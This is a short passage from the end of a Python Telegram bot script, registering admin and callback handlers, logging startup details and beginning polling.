    app.add_handler(CommandHandler("admin",     cmd_admin))
    app.add_handler(CallbackQueryHandler(handle_callback))

    app.post_init = on_startup

    log.info(f"Bot starting — {len(APIS)} APIs — admin IDs: {ADMIN_IDS}")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()